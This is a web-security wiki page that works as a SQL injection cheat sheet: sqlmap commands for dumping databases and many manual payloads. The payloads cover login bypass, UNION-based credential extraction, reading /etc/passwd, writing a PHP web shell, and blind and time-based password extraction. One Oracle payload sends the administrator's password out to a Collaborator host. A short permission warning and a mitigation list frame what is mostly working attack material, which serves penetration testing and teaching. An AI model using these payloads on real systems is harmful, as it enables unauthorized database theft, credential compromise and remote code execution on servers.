[Home](../README.md) / [Web security](README.md) / Injection

# SQLMap and SQL injection commands

| Reference | Details |
|---|---|
| **Summary** | Command and payload reference for detecting and exploiting SQL injection. |
| **Impact** | Disclosure or modification of the database. Automated testing can also overload a live system. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-89](https://cwe.mitre.org/data/definitions/89.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | Parameters that have shown signs of SQL injection |
| **Tools** | SQLMap |
| **Remediation** | Use parameterized queries (prepared statements). |

**On this page:** [Description](#description) · [Impact](#impact) · [SQLMap commands](#sqlmap-commands) · [Basic SQL](#basic-sql) · [UNION-based](#union-based) · [Login and test payloads](#login-and-test-payloads) · [Current user and privileges (MySQL)](#current-user-and-privileges-mysql) · [Read and write files (MySQL)](#read-and-write-files-mysql) · [Blind SQLi](#blind-sqli) · [Mitigation](#mitigation)

For the explanation, start with [SQL injection](08-sql-injection.md).

> Use these only with permission. High `--level` and `--risk` values and `OR` payloads can change data or slow down a live system.

## Description

SQLMap is a free tool that finds SQL injection and reads the database for you. This page also lists manual payloads, for when you want to do it by hand.

## Impact

The impact is the same as for [SQL injection](08-sql-injection.md). The tool itself can also cause harm: it sends many requests, and some payloads can change data. Start with low settings.

## SQLMap commands

| Goal | From a URL (GET) | From a saved request (POST) |
|---|---|---|
| List databases | `sqlmap -u "URL" --dbs` | `sqlmap -r req.txt -p PARAM --dbs` |
| List tables | `sqlmap -u "URL" -D DB --tables` | `sqlmap -r req.txt -p PARAM -D DB --tables` |
| List columns | `sqlmap -u "URL" -D DB -T TABLE --columns` | `sqlmap -r req.txt -D DB -T TABLE --columns` |
| Dump everything | `sqlmap -u "URL" -D DB --dump-all` | `sqlmap -r req.txt -p PARAM -D DB --dump-all` |

`URL` is an address such as `https://testsite.com/page.php?id=7`.

### Dump one column

```bash
sqlmap -u "http://target/lab?id=1" -p id --dbms=PostgreSQL -D your_db_name -T your_table -C "your_column" --dump --batch
```

### Crawl a site for injection points

```bash
sqlmap -u https://example.com/ --batch --crawl=2
```

### Blind injection

```bash
sqlmap -r login.req -p username --technique=B --delay=5 --time-sec=10 --user-agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" --level=5 --risk=3 --dbs --ignore-code 500,401 --batch --dump-all
```

### Through Burp, with a known database

```bash
sqlmap -r test.txt --batch --dbms=oracle --force-ssl --proxy http://127.0.0.1:8080
sqlmap -r test.txt --batch --dbms=oracle --force-ssl --proxy http://127.0.0.1:8080 --technique B --level 5
sqlmap -r test.txt --batch --dbms=oracle --force-ssl --proxy http://127.0.0.1:8080 --technique BT --level 5
```

### With a login header

```bash
sqlmap -u "https://api.example.com/search?query=*" --headers="Authorization: Bearer <TOKEN>" --dbs --technique BTS --threads 7 --flush-session
```

### With a filter bypass

```bash
sqlmap -r sqlexample1.txt --dbms=mysql --technique=E --banner --level=5 --risk=3 --tamper=space2comment --batch --dbs
```

## Basic SQL

```bash
mysql -h HOST -P 3307 -u USER -p
```

```sql
USE employees;
SELECT dept_no FROM departments WHERE dept_name='Development';
```

## UNION-based

Both queries need the same number of columns. Fill unused columns with numbers:

```sql
SELECT * FROM products WHERE product_id = '1' UNION SELECT username, 2 FROM passwords
```

Work from the database down to the data:

1. **Current database**

```sql
cn' UNION SELECT 1,database(),2,3-- -
```

2. **All databases**

```sql
' UNION SELECT 1,schema_name,3,4 FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

3. **Tables in the `dev` database**

```sql
cn' UNION SELECT 1,TABLE_NAME,TABLE_SCHEMA,4 FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='dev'-- -
```

4. **Columns in the `credentials` table**

```sql
cn' UNION SELECT 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA FROM INFORMATION_SCHEMA.COLUMNS WHERE table_name='credentials'-- -
```

5. **The data**

```sql
cn' UNION SELECT 1,username,password,4 FROM dev.credentials-- -
```

Use only the table name if it is in the current database.

### Example with 11 columns

```sql
+UNION+SELECT+1,table_name,3,4,5,6,7,8,9,10,11+FROM information_schema.tables WHERE table_schema = database() --
2+UNION+SELECT+1,table_name,3,4,5,6,column_name,8,9,10,11+FROM information_schema.columns WHERE table_schema = database() AND table_name = 'users' --
SELECT 1,name,3,4,5,6,pass,8,9,10,11 FROM acuart.users
```

## Login and test payloads

```text
" or 1=1#
' OR 1=1--+
' OR 1=1--
' OR '1'='1--+
' OR '1'='1--
' OR 1=1#
" OR 1=1--+
" OR 1=1--
" OR "1"="1--+
" OR "1"="1--
') OR 1=1--+
') OR '1'='1--+
") OR 1=1--+
") OR "1"="1--+
' OR 1=1/*
' OR 1=1;--
admin' OR 1=1--+
admin' OR '1'='1--+
' OR 1=1-- -
1' OR 1=1--+
1" OR 1=1--+
') OR ('1'='1--+
") OR ("1"="1--+
' OR 'x'='x--+
' OR 0=0--+
' OR true--+
' OR 1=1 LIMIT 1--+
```

## Current user and privileges (MySQL)

1. **Who am I?**

```sql
SELECT USER()
SELECT CURRENT_USER()
cn' UNION SELECT 1, user(), 3, 4-- -
' UNION SELECT 1, user, 3, 4 FROM mysql.user-- -
```

2. **Am I a super user?** `Y` means yes:

```sql
cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user="root"-- -
```

3. **Which privileges do I have?** Without `WHERE`, it lists all users:

```sql
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -
```

## Read and write files (MySQL)

### Read

This needs the `FILE` privilege. For source code, open the page source with `Ctrl+U`:

```sql
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -
cn' UNION SELECT 1, LOAD_FILE("/var/www/html/search.php"), 3, 4-- -
```

### Write

This needs:

1. The `FILE` privilege
2. A `secure_file_priv` setting that allows it. An empty value means any folder
3. Write access to the target folder

Check the setting:

```sql
cn' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables WHERE variable_name="secure_file_priv"-- -
```

Write a harmless proof file first, using [SELECT INTO OUTFILE](https://mariadb.com/kb/en/select-into-outfile/):

```sql
SELECT * FROM users INTO OUTFILE '/tmp/credentials';
cn' UNION SELECT 1,'file written successfully!',3,4 INTO OUTFILE '/var/www/html/proof.txt'-- -
```

In a lab, the same method can write a web shell:

```sql
cn' UNION SELECT "",'<?php system($_REQUEST[0]); ?>', "", "" INTO OUTFILE '/var/www/html/shell.php'-- -
```

Then open `http://SERVER_IP:PORT/shell.php?0=id`.

## Blind SQLi

### Conditional responses

**Length of the database name**

| Database | Test |
|---|---|
| MySQL | `' OR CHAR_LENGTH((SELECT DATABASE())) > 5 -- -` |
| PostgreSQL | `' OR LENGTH(current_database()) > 5 -- -` |
| MSSQL | `' AND LEN(DB_NAME()) > 5 --` |
| Oracle | `' OR (SELECT LENGTH(global_name) FROM global_name) > 5 --` |

**PostgreSQL, step by step**

Replace `{idx}` with the table number from 0, `{pos}` with the character position from 1, and `{ch}` with the character to test.

1. Database name, one character at a time:

```sql
' AND SUBSTRING((SELECT current_database()) FROM {pos} FOR 1) = '{ch}' -- -
```

2. Number of tables:

```sql
' AND (SELECT count(*) FROM information_schema.tables WHERE table_catalog = '<DBNAME>' AND table_schema NOT IN ('pg_catalog','information_schema')) > 1 -- -
```

3. Table names:

```sql
' AND SUBSTRING((SELECT table_name FROM information_schema.tables WHERE table_catalog = '<DBNAME>' AND table_schema NOT IN ('pg_catalog','information_schema') ORDER BY table_schema, table_name LIMIT 1 OFFSET {idx}) FROM {pos} FOR 1) = '{ch}' -- -
```

4. Number of columns:

```sql
' AND (SELECT count(*) FROM information_schema.columns WHERE table_catalog = '<DBNAME>' AND table_schema NOT IN ('pg_catalog','information_schema') AND table_name = '<TABLENAME>') > {N} -- -
```

5. Column names:

```sql
' AND SUBSTRING((SELECT column_name FROM information_schema.columns WHERE table_catalog = '<DBNAME>' AND table_schema NOT IN ('pg_catalog','information_schema') AND table_name = '<TABLENAME>' ORDER BY column_name LIMIT 1 OFFSET {idx}) FROM {pos} FOR 1) = '{ch}' -- -
```

6. The administrator's password:

```sql
' AND SUBSTRING((SELECT COALESCE(password::text,'') FROM users WHERE username = 'administrator' LIMIT 1) FROM {pos} FOR 1) = '{ch}' -- -
```

### Conditional errors (Oracle)

A 500 error means the guess is correct, and 200 means it is wrong:

```sql
'||(SELECT CASE WHEN SUBSTR(password,2,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

### Time delays

SQL Server:

```sql
'; IF (SUBSTRING(@@version,1,1)='M') WAITFOR DELAY '0:0:15' --
```

PostgreSQL. A 10-second delay means the guess is correct:

```sql
'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,2,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

### Out-of-band (Oracle)

Confirm the flaw with a request to Collaborator:

```sql
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//YOUR-COLLABORATOR/">+%25remote%3b]>'),'/l')+FROM+dual--
```

Send the password as part of the domain name:

```sql
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.YOUR-COLLABORATOR/">+%25remote%3b]>'),'/l')+FROM+dual--
```

## Mitigation

- Use prepared statements. They stop nearly everything on this page.
- Give the database account only the rights it needs, and never `FILE` or admin rights.
- Hide database errors.
- Limit request rates and alert on unusual ones, such as many quotes or `UNION` keywords.

---

Previous: [SQL injection](08-sql-injection.md) | Next: [NoSQL injection](10-nosql-injection.md)
